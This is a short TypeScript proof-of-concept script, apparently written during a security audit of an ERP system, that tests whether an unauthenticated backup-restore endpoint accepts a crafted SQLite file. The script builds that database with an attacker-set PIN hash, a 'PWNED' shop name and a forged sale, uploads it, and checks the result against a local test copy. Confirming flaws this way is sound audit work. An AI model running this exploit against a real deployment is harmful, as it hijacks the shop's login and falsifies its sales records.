// Second Phase 0 proof: can an attacker-authored SQLite file (only the 7 core
// table names) be installed over the live database without any authentication?
process.env.NODE_ENV = 'test';
process.env.DATABASE_PATH = '/tmp/opencode/audit-phase0/erp-copy2.sqlite';
process.env.HARDWARE_DISABLED = '1';

import { createRequire } from 'module';
import fs from 'fs';
const require = createRequire(import.meta.url);
const { DatabaseSync } = require('node:sqlite');

const repo = '/home/admin/VibeCoding/JaziraERP';
const evilPath = '/tmp/opencode/audit-phase0/evil.sqlite';
try { fs.unlinkSync(evilPath); } catch {}

// Build the attacker's database: core tables only, own credentials inside.
const evil = new DatabaseSync(evilPath);
for (const t of ['settings', 'product_families', 'products', 'customers', 'register_sessions', 'sales', 'sale_items']) {
  evil.exec(`CREATE TABLE ${t} (id TEXT PRIMARY KEY, key TEXT, value TEXT, name TEXT, created_at TEXT, updated_at TEXT)`);
}
evil.exec(`INSERT INTO settings (id, key, value) VALUES ('s1','pin_hash','ATTACKER-CONTROLLED'),('s2','shop_name','PWNED')`);
evil.exec(`INSERT INTO sales (id, name, created_at) VALUES ('forged-sale','FAKE REVENUE','2026-01-01')`);
evil.close();

const mod: any = await import(`file://${repo}/server/index.ts`);
const server = mod.default.listen(3112, '127.0.0.1');
await new Promise<void>(r => server.once('listening', () => r()));
const base = 'http://127.0.0.1:3112';

const file_data = fs.readFileSync(evilPath).toString('base64');
const res = await fetch(base + '/api/backups/restore', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ file_data })
});
const body = await res.text();

const afterSettings = await fetch(base + '/api/settings').then(r => r.json()).catch(() => null);
const afterSales = await fetch(base + '/api/sales').then(r => r.json()).catch(e => String(e));

console.log(JSON.stringify({
  restore_status: res.status,
  restore_body: body.slice(0, 300),
  settings_pin_hash_after: afterSettings?.pin_hash ?? null,
  settings_shop_name_after: afterSettings?.shop_name ?? null,
  sales_after: Array.isArray(afterSales) ? afterSales.map((s: any) => s.id) : String(afterSales).slice(0, 200)
}, null, 2));
server.close();
process.exit(0);
